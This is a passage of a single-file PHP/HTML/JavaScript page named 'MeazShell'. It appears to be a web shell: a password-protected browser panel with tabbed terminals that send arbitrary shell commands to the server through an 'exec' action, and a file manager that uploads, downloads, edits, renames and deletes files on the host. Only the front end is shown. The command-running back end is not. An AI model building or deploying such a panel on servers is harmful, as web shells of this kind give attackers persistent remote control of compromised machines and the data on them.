.box input{width:100%;background:var(--bg);border:1px solid var(--bd);padding:10px 12px;outline:0;font-family:var(--font);margin-bottom:12px}
.box input:focus{border-color:var(--a)}
.box button{width:100%;border:0;padding:10px;background:var(--a);color:#0c0c0c;font-weight:700;cursor:pointer;font-family:var(--font)}
.box button:hover{filter:brightness(1.08)}
.box .e{display:none;color:var(--r);font-size:12px;margin-top:10px;font-family:var(--font)}.box .e.on{display:block}
#app{display:none;height:100%;flex-direction:column}#app.on{display:flex}
.bar{display:flex;align-items:center;gap:10px;padding:6px 10px;background:var(--p);border-bottom:1px solid var(--bd);flex-shrink:0}
.bar .n{font-family:var(--font);font-weight:700;color:var(--a);font-size:13px}
.bar .m{flex:1;font-family:var(--font);font-size:11px;color:var(--m);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.bar .a{display:flex;gap:4px}
.b{background:var(--p2);border:1px solid var(--bd);padding:4px 9px;font-size:11px;cursor:pointer;font-family:var(--font);color:var(--t)}
.b:hover{border-color:var(--a);color:var(--a)}.b.on{border-color:var(--a);color:var(--a)}.b.d:hover{color:var(--r);border-color:var(--r)}
.main{flex:1;min-height:0;display:flex}
.side{width:280px;background:var(--p);border-right:1px solid var(--bd);display:flex;flex-direction:column;flex-shrink:0}
.side.off{display:none}
.side .h{padding:8px;border-bottom:1px solid var(--bd);display:flex;flex-direction:column;gap:6px}
.side .path{font-family:var(--font);font-size:11px;color:var(--path);word-break:break-all}
.side .tools{display:flex;flex-wrap:wrap;gap:4px}
.side .tools .b{padding:3px 7px}
.side input{width:100%;background:var(--bg);border:1px solid var(--bd);padding:6px 8px;font-family:var(--font);font-size:12px;outline:0}
.side .list{flex:1;overflow:auto}
.fi{display:flex;gap:6px;padding:4px 8px;cursor:pointer;font-family:var(--font);font-size:12px;align-items:center}
.fi:hover{background:#252526}.fi .nm{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}.fi.d .nm{color:var(--b)}.fi .sz{color:var(--m);font-size:10px}
.rsz{width:4px;cursor:col-resize;flex-shrink:0;background:transparent}.rsz:hover{background:var(--a)}
.ta{flex:1;min-width:0;display:flex;flex-direction:column;background:var(--bg)}
.tabs{display:flex;align-items:flex-end;background:var(--p);border-bottom:1px solid var(--bd);padding:0 4px;min-height:32px;overflow-x:auto;flex-shrink:0}
.tab{padding:6px 12px;font-family:var(--font);font-size:11px;color:var(--m);cursor:pointer;border:1px solid transparent;border-bottom:0;display:flex;gap:8px;align-items:center;max-width:160px}
.tab.on{background:var(--bg);color:var(--t);border-color:var(--bd)}.tab .x{opacity:.4}.tab .x:hover{opacity:1;color:var(--r)}
.tab+ .add,.tabs .add{margin:4px;width:24px;height:24px;border:1px dashed var(--bd);background:0;color:var(--m);cursor:pointer;font-size:14px}
.tabs .add:hover{color:var(--a);border-color:var(--a)}
.pan{flex:1;min-height:0;display:none;flex-direction:column}.pan.on{display:flex}
.term{flex:1;min-height:0;display:flex;flex-direction:column;margin:0;background:#0c0c0c}
.scr{flex:1;overflow:auto;padding:10px 12px 4px;font-family:var(--font);font-size:13px;line-height:1.45;white-space:pre-wrap;word-break:break-word}
.scr::-webkit-scrollbar{width:8px}.scr::-webkit-scrollbar-thumb{background:#333}
.lin{color:var(--t)}.lout{color:#cccccc}.lerr{color:#f48771}
.a-31{color:#f14c4c}.a-32{color:#23d18b}.a-33{color:#f5f543}.a-34{color:#3b8eea}.a-35{color:#d670d6}.a-36{color:#29b8db}.a-90{color:#666}.a-1{font-weight:700}
.row{display:flex;align-items:flex-start;gap:6px;padding:2px 12px 10px;font-family:var(--font);font-size:13px}
.pr{color:var(--pr);user-select:none;white-space:nowrap;padding-top:1px}
.cmd{flex:1;background:0;border:0;outline:0;color:var(--t);font-family:var(--font);font-size:13px;line-height:1.45;resize:none;min-height:18px;max-height:120px;caret-color:var(--a)}
.st{display:flex;gap:12px;padding:4px 10px;font-family:var(--font);font-size:10px;color:var(--m);border-top:1px solid var(--bd);background:var(--p);flex-wrap:wrap}
.st b{color:var(--t);font-weight:600}
#ctx{display:none;position:fixed;z-index:99;background:var(--p2);border:1px solid var(--bd);min-width:150px;padding:2px}
#ctx.on{display:block}#ctx button{display:block;width:100%;text-align:left;background:0;border:0;padding:7px 10px;font-family:var(--font);font-size:11px;cursor:pointer}
#ctx button:hover{background:#094771}#ctx hr{border:0;border-top:1px solid var(--bd);margin:2px 0}
#ed{display:none;position:fixed;inset:0;z-index:80;background:rgba(0,0,0,.7);align-items:center;justify-content:center;padding:16px}
#ed.on{display:flex}
.ed{width:min(920px,100%);height:min(85vh,880px);background:var(--p);border:1px solid var(--bd);display:flex;flex-direction:column}
.ed .eh{display:flex;align-items:center;gap:8px;padding:8px 10px;border-bottom:1px solid var(--bd);font-family:var(--font);font-size:12px}
.ed .eh .nm{flex:1;color:var(--path);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.ed textarea{flex:1;border:0;outline:0;resize:none;padding:12px;background:#1e1e1e;color:var(--t);font-family:var(--font);font-size:13px;line-height:1.45;tab-size:4}
.ed .ef{display:flex;justify-content:flex-end;gap:6px;padding:8px;border-top:1px solid var(--bd)}
#toast{position:fixed;bottom:12px;right:12px;z-index:200;display:flex;flex-direction:column;gap:6px;pointer-events:none}
.toast{background:var(--p2);border:1px solid var(--bd);padding:8px 12px;font-family:var(--font);font-size:11px}
@media(max-width:720px){.side{position:absolute;left:0;top:34px;bottom:0;z-index:20;width:min(280px,90vw)}.rsz{display:none}}
</style>
</head>
<body>
<div id="login"<?= $ok ? ' style="display:none"' : '' ?>>
  <div class="box">
    <h1>MeazShell</h1>
    <form id="lf">
      <input type="password" id="pw" placeholder="password" autofocus required>
      <button type="submit" id="lb">login</button>
      <div class="e" id="le">auth failed</div>
    </form>
  </div>
</div>
<div id="app" class="<?= $ok ? 'on' : '' ?>">
  <div class="bar">
    <div class="n">MeazShell</div>
    <div class="m" id="meta"></div>
    <div class="a">
      <button class="b on" type="button" id="bf">files</button>
      <button class="b" type="button" id="bu">upload</button>
      <button class="b" type="button" id="bc">clear</button>
      <button class="b d" type="button" id="bo">logout</button>
    </div>
  </div>
  <div class="main">
    <aside class="side" id="side">
      <div class="h">
        <div class="path" id="sp">—</div>
        <input id="sf" placeholder="filter">
        <div class="tools">
          <button class="b" type="button" id="bup">..</button>
          <button class="b" type="button" id="bh">~</button>
          <button class="b" type="button" id="br">↻</button>
          <button class="b" type="button" id="bnf">+f</button>
          <button class="b" type="button" id="bnd">+d</button>
        </div>
      </div>
      <div class="list" id="sl"></div>
    </aside>
    <div class="rsz" id="rsz"></div>
    <div class="ta">
      <div class="tabs" id="tabs"><button class="add" type="button" id="tadd">+</button></div>
      <div id="pans" style="flex:1;min-height:0;display:flex;flex-direction:column"></div>
      <div class="st">
        <span>shell <b id="ss">—</b></span>
        <span>user <b id="su">—</b></span>
        <span>host <b id="sh">—</b></span>
        <span>cwd <b id="sc">—</b></span>
      </div>
    </div>
  </div>
</div>
<div id="ctx"></div>
<div id="ed">
  <div class="ed">
    <div class="eh"><span>nano</span><span class="nm" id="en"></span><button class="b" type="button" id="ex">x</button></div>
    <textarea id="eb" spellcheck="false"></textarea>
    <div class="ef"><button class="b" type="button" id="ec">close</button><button class="b" type="button" id="es" style="background:var(--a);color:#0c0c0c;border:0">save</button></div>
  </div>
</div>
<input type="file" id="fi" multiple hidden>
<div id="toast"></div>
<script>
(function(){
const S={csrf:<?=json_encode($csrf0)?>,cwd:<?=json_encode($cwd0)?>,info:<?=json_encode($inf0)?>,ok:<?=$ok?'true':'false'?>,tabs:[],act:null,sp:<?=json_encode($cwd0)?>,items:[],q:'',ep:null,shell:''};
const $=id=>document.getElementById(id);
const esc=s=>String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
function toast(m,ok){const t=document.createElement('div');t.className='toast';t.textContent=m;t.style.borderColor=ok===false?'var(--r)':'var(--g)';$('toast').appendChild(t);setTimeout(()=>t.remove(),2500)}
function ansi(t){let s=esc(t);s=s.replace(/\x1b\[0m/g,'</span>');s=s.replace(/\x1b\[([0-9;]+)m/g,(_,c)=>'<span class="'+c.split(';').map(x=>x==='1'?'a-1':'a-'+x).join(' ')+'">');return s}
async function api(a,b,form){
  const o={credentials:'same-origin',headers:{Accept:'application/json'}};
  if(form){o.method='POST';o.body=b}
  else if(b!==undefined){o.method='POST';o.headers['Content-Type']='application/json';o.body=JSON.stringify(Object.assign({csrf:S.csrf},b||{}))}
  const r=await fetch('?action='+encodeURIComponent(a),o);
  let d={};try{d=await r.json()}catch(e){d={ok:false}}
  if(d.csrf)S.csrf=d.csrf;return{r,d}
}
let seq=0;
function ntab(){
  const id='t'+(++seq);
  const t={id,title:'bash',hist:[],hi:-1,busy:false,cwd:S.cwd};
  try{t.hist=JSON.parse(localStorage.getItem('mz_'+id)||'[]')}catch(e){}
  S.tabs.push(t);rtabs();cpan(t);act(id);return t
}
function cpan(t){
  const p=document.createElement('div');p.className='pan';p.id='p'+t.id;
  p.innerHTML='<div class="term"><div class="scr" id="s'+t.id+'"></div><div class="row"><span class="pr" id="r'+t.id+'">$</span><textarea class="cmd" id="c'+t.id+'" rows="1" spellcheck="false"></textarea></div></div>';
  $('pans').appendChild(p);
  const c=$('c'+t.id);
  c.onkeydown=e=>key(e,t);
  c.oninput=()=>{c.style.height='auto';c.style.height=Math.min(c.scrollHeight,120)+'px'};
  $('s'+t.id).onclick=()=>{if(!t.busy)c.focus()};
  scwd(t,t.cwd||S.cwd)
}
function rtabs(){
  const box=$('tabs');[...box.querySelectorAll('.tab')].forEach(e=>e.remove());
  const add=$('tadd');
  S.tabs.forEach(t=>{
    const e=document.createElement('div');e.className='tab'+(S.act===t.id?' on':'');
    e.innerHTML='<span class="tx"></span><span class="x">×</span>';e.querySelector('.tx').textContent=t.title;
    e.onclick=ev=>{if(ev.target.classList.contains('x')){xtab(t.id);return}act(t.id)};
    box.insertBefore(e,add)
  })
}
function act(id){
  S.act=id;S.tabs.forEach(t=>{const p=$('p'+t.id);if(p)p.classList.toggle('on',t.id===id)});rtabs();
  const t=S.tabs.find(x=>x.id===id);if(t){sst(t.cwd||S.cwd);setTimeout(()=>$('c'+id)?.focus(),15)}
}
function xtab(id){
  if(S.tabs.length<=1)return;const i=S.tabs.findIndex(t=>t.id===id);if(i<0)return;
  S.tabs.splice(i,1);$('p'+id)?.remove();if(S.act===id)act(S.tabs[Math.max(0,i-1)].id);else rtabs()
}
function cur(){return S.tabs.find(t=>t.id===S.act)}
function scwd(t,cwd){
  t.cwd=cwd;S.cwd=cwd;sst(cwd);
  const pr=$('r'+t.id);if(!pr)return;
  const parts=String(cwd).replace(/[\\/]+$/,'').split(/[\\/]/);
  const leaf=parts[parts.length-1]||cwd;
  const u=(S.info&&S.info.user)||'user',h=(S.info&&S.info.host)||'host';
  pr.innerHTML='<span style="color:var(--g)">'+esc(u)+'@'+esc(h)+'</span>:<span style="color:var(--path)">'+esc(leaf)+'</span>$'
}
function sst(c){$('sc').textContent=c||'—'}
function sinfo(i){
  if(!i)return;S.info=i;
  if(i.shell){S.shell=i.shell;$('ss').textContent=i.shell}
  if(i.user)$('su').textContent=i.user;
  if(i.host)$('sh').textContent=i.host;
  $('meta').textContent=[i.user,i.host,i.shell,i.os].filter(Boolean).join(' · ');
  if(i.cwd)S.cwd=i.cwd
}
function app(t,html,cls){
  const s=$('s'+t.id);if(!s)return;const d=document.createElement('div');d.className=cls||'lout';d.innerHTML=html;s.appendChild(d);s.scrollTop=s.scrollHeight
}
async function run(t,line){
  if(t.busy)return;
  const pr=$('r'+t.id);
  app(t,esc((pr?pr.textContent:'$')+' '+line),'lin');
  if(!String(line).trim())return;
  t.hist.push(line);if(t.hist.length>400)t.hist.shift();
  try{localStorage.setItem('mz_'+t.id,JSON.stringify(t.hist.slice(-200)))}catch(e){}
  t.hi=t.hist.length;t.busy=true;const c=$('c'+t.id);if(c)c.disabled=true;
  try{
    const{r,d}=await api('exec',{cmd:line,cwd:t.cwd||S.cwd});
    if(r.status===401||d.auth===false){slog();return}
    if(d.shell){S.shell=d.shell;$('ss').textContent=d.shell}
    if(d.user)$('su').textContent=d.user;
    if(d.host)$('sh').textContent=d.host;
    if(d.clear)$('s'+t.id).innerHTML='';
    else if(d.output)app(t,ansi(d.output),d.ok===false?'lerr':'lout');
    if(d.logout){slog();return}
    if(d.cwd)scwd(t,d.cwd);
    if(d.editor)oed(d.editor);
    if(d.download)location='?action=download&path='+encodeURIComponent(d.download.path);
    if(/^(cd|mkdir|rm|mv|cp|touch|nano|rmdir)\b/i.test(line.trim())||d.cwd)fls(d.cwd||S.sp||S.cwd)
  }catch(e){app(t,esc(String(e.message)),'lerr')}
  finally{t.busy=false;if(c&&S.ok){c.disabled=false;c.focus()}}
}
async function key(e,t){
  const c=e.target;
  if(e.key==='Enter'&&!e.shiftKey){e.preventDefault();const v=c.value;c.value='';c.style.height='auto';run(t,v);return}
  if(e.key==='ArrowUp'){e.preventDefault();if(!t.hist.length)return;if(t.hi>0)t.hi--;else t.hi=0;c.value=t.hist[t.hi]||'';return}
  if(e.key==='ArrowDown'){e.preventDefault();if(t.hi<t.hist.length-1){t.hi++;c.value=t.hist[t.hi]||''}else{t.hi=t.hist.length;c.value=''}return}
  if(e.key==='l'&&(e.ctrlKey||e.metaKey)){e.preventDefault();$('s'+t.id).innerHTML='';return}
  if(e.key==='Tab'){e.preventDefault();await comp(t,c);return}
  if(e.key==='c'&&e.ctrlKey&&c.selectionStart===c.selectionEnd&&!c.value){e.preventDefault();app(t,'^C\n','lout')}
}
async function comp(t,c){
  const v=c.value,m=v.match(/(\S+)$/);if(!m)return;
  const{d}=await api('complete',{partial:m[1]});
  if(!d.ok||!d.matches||!d.matches.length)return;
  if(d.matches.length===1){const base=m[1].replace(/[^\\/]+$/,'');c.value=v.slice(0,m.index)+base+d.matches[0].name;return}
  app(t,esc(d.matches.map(x=>x.name).join('  ')+'\n'),'lout')
}
async function fls(path){
  const{d}=await api('ls',{path:path||S.sp||S.cwd});
  if(!d.ok)return;S.sp=d.path;S.items=d.items||[];$('sp').textContent=d.path;rfl()
}
function rfl(){
  const q=(S.q||'').toLowerCase(),list=$('sl'),items=S.items.filter(i=>!q||i.name.toLowerCase().includes(q));
  list.innerHTML='';
  items.forEach(it=>{
    const r=document.createElement('div');r.className='fi'+(it.type==='dir'?' d':'');
    r.innerHTML='<span class="nm"></span><span class="sz"></span>';
    r.querySelector('.nm').textContent=it.name+(it.type==='dir'&&it.name!=='..'?'/':'');
    r.querySelector('.sz').textContent=it.type==='dir'?'':(it.hsize||'');
    r.onclick=()=>fclk(it);r.ondblclick=()=>fdbl(it);r.oncontextmenu=e=>{e.preventDefault();ctx(e,it)};list.appendChild(r)
  })
}
async function fclk(it){
  if(it.type!=='dir')return;await fls(it.path);
  const t=cur();if(t){const{d}=await api('cd',{path:it.path});if(d.ok)scwd(t,d.cwd)}
}
async function fdbl(it){
  if(it.type==='dir')return fclk(it);
  const{d}=await api('read',{path:it.path});if(d.ok)oed(d)
}
function ctx(e,it){
  const m=$('ctx');m.innerHTML='';
  const add=(l,f)=>{const b=document.createElement('button');b.textContent=l;b.onclick=()=>{m.classList.remove('on');f()};m.appendChild(b)};
  const q=s=>/[\s'"\\]/.test(s)?"'"+s.replace(/'/g,"'\\''")+"'":s;
  if(it.type==='dir'&&it.name!=='..'){add('cd',()=>fclk(it));add('ls',()=>{const t=cur();if(t)run(t,'ls -la '+q(it.path))})}
  if(it.type==='file'){add('nano',()=>fdbl(it));add('cat',()=>{const t=cur();if(t)run(t,'cat '+q(it.path))});add('download',()=>{location='?action=download&path='+encodeURIComponent(it.path)})}
  add('path',()=>{navigator.clipboard.writeText(it.path)});
  add('insert',()=>{const t=cur();if(!t)return;const c=$('c'+t.id);c.value=(c.value?c.value+' ':'')+q(it.path);c.focus()});
  if(it.name!=='..'){m.appendChild(document.createElement('hr'));
    add('rename',async()=>{const n=prompt('name',it.name);if(!n||n===it.name)return;await api('rename',{path:it.path,name:n});fls(S.sp)});
    add('rm',async()=>{if(!confirm('rm '+it.name+'?'))return;await api('delete',{path:it.path});fls(S.sp)})}
  m.classList.add('on');m.style.left=Math.min(e.clientX,innerWidth-160)+'px';m.style.top=Math.min(e.clientY,innerHeight-200)+'px'
}
document.onclick=()=>$('ctx').classList.remove('on');
function oed(ed){S.ep=ed.path;$('en').textContent=ed.path;$('eb').value=ed.content||'';$('eb').readOnly=ed.writable===false;$('ed').classList.add('on');$('eb').focus()}
function ced(){$('ed').classList.remove('on');S.ep=null;const t=cur();if(t)$('c'+t.id)?.focus()}
async function sed(){if(!S.ep)return;const{d}=await api('save',{path:S.ep,content:$('eb').value});toast(d.ok?'saved':'fail',d.ok)}
$('es').onclick=sed;$('ex').onclick=ced;$('ec').onclick=ced;
document.onkeydown=e=>{if(!$('ed').classList.contains('on'))return;if(e.key==='Escape'){e.preventDefault();ced()}if((e.ctrlKey||e.metaKey)&&e.key==='s'){e.preventDefault();sed()}};
$('bf').onclick=()=>{const s=$('side');s.classList.toggle('off');$('bf').classList.toggle('on',!s.classList.contains('off'))};
$('bup').onclick=()=>fls((S.sp||'').replace(/[\\/][^\\/]+$/,'')||'/');
$('bh').onclick=async()=>{const h=(S.info&&S.info.home)||S.cwd;await fls(h);const t=cur();if(t){const{d}=await api('cd',{path:h});if(d.ok)scwd(t,d.cwd)}};
$('br').onclick=()=>fls(S.sp);
$('bnf').onclick=async()=>{const n=prompt('file');if(!n)return;const{d}=await api('touch',{path:S.sp,name:n});if(d.ok){fls(S.sp);if(d.path){const r=await api('read',{path:d.path});if(r.d.ok)oed(r.d)}}};
$('bnd').onclick=async()=>{const n=prompt('dir');if(!n)return;await api('mkdir',{path:S.sp,name:n});fls(S.sp)};
$('sf').oninput=e=>{S.q=e.target.value;rfl()};
$('bc').onclick=()=>{const t=cur();if(t)$('s'+t.id).innerHTML=''};
$('bo').onclick=async()=>{await api('logout');slog()};
$('tadd').onclick=()=>ntab();
$('bu').onclick=()=>$('fi').click();
$('fi').onchange=async function(){const fs=[...this.files];this.value='';for(const f of fs){const fd=new FormData();fd.append('csrf',S.csrf);fd.append('path',S.sp||S.cwd);fd.append('file',f);await api('upload',fd,true)}fls(S.sp)};
(function(){const r=$('rsz'),s=$('side');let x=0,w=0;r.onmousedown=e=>{x=e.clientX;w=s.getBoundingClientRect().width;const mv=e2=>{s.style.width=Math.min(Math.max(180,w+(e2.clientX-x)),innerWidth*.55)+'px'};const up=()=>{removeEventListener('mousemove',mv);removeEventListener('mouseup',up)};addEventListener('mousemove',mv);addEventListener('mouseup',up)}})();
function sapp(){$('login').style.display='none';$('app').classList.add('on');S.ok=true;if(!S.tabs.length)ntab();sinfo(S.info);fls(S.cwd)}
function slog(){$('app').classList.remove('on');$('login').style.display='flex';S.ok=false;S.tabs=[];S.act=null;$('pans').innerHTML='';$('tabs').querySelectorAll('.tab').forEach(t=>t.remove());$('pw').value='';$('pw').focus()}
$('lf').onsubmit=async e=>{
  e.preventDefault();const b=$('lb'),er=$('le');er.classList.remove('on');b.disabled=true;
  try{
    const r=await fetch('?action=login',{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/json',Accept:'application/json'},body:JSON.stringify({password:$('pw').value})});
    const d=await r.json();
    if(d.ok){S.csrf=d.csrf;S.cwd=d.cwd;S.info=d.info||{};sapp()}else{er.classList.add('on')}
  }catch(ex){er.classList.add('on')}
  b.disabled=false
};
if(S.ok)sapp();
})();
</script>
</body>
</html>
